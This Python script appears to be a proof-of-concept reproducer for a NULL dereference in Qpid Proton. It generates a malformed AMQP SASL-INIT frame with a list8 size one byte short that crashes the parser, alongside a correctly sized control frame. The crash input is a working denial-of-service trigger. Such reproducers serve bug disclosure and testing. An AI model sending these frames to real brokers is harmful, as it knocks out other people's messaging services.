#!/usr/bin/env python3
"""Generate the AMQP SASL-INIT frames for the Qpid Proton NULL dereference.

Outputs two files:
  POC-list8-short.bin    -> list8 declared size 0x07 (one byte short) : crashes
  CTRL-list8-correct.bin -> list8 declared size 0x08 (correct)        : safe

Frame layout:
  AMQP\x03\x01\x00\x00            protocol header, proto-id 3 = SASL
  <size:4><doff=2><type=0><chan=0x8000>
  00 53 41                         descriptor 0x41 = amqp:sasl-init:list
  c0 <size> <count=1>              list8
  a3 05 "PLAIN"                    symbol8 mechanism
"""
import struct
from pathlib import Path

HEADER = b"AMQP\x03\x01\x00\x00"


def frame(body: bytes) -> bytes:
    return HEADER + struct.pack(">IBBH", 8 + len(body), 2, 0x00, 0x8000) + body


def body(list_size: int) -> bytes:
    # descriptor + list8(type c0, size, count 1) + symbol8 "PLAIN"
    return bytes([0x00, 0x53, 0x41, 0xC0, list_size, 0x01, 0xA3, 0x05]) + b"PLAIN"


def main() -> None:
    out = Path(__file__).resolve().parent
    poc = frame(body(0x07))    # actual content is 8 bytes -> short by one
    ctrl = frame(body(0x08))   # correct
    (out / "POC-list8-short.bin").write_bytes(poc)
    (out / "CTRL-list8-correct.bin").write_bytes(ctrl)
    print(f"POC  {len(poc):2d}B {poc.hex()}")
    print(f"CTRL {len(ctrl):2d}B {ctrl.hex()}")


if __name__ == "__main__":
    main()
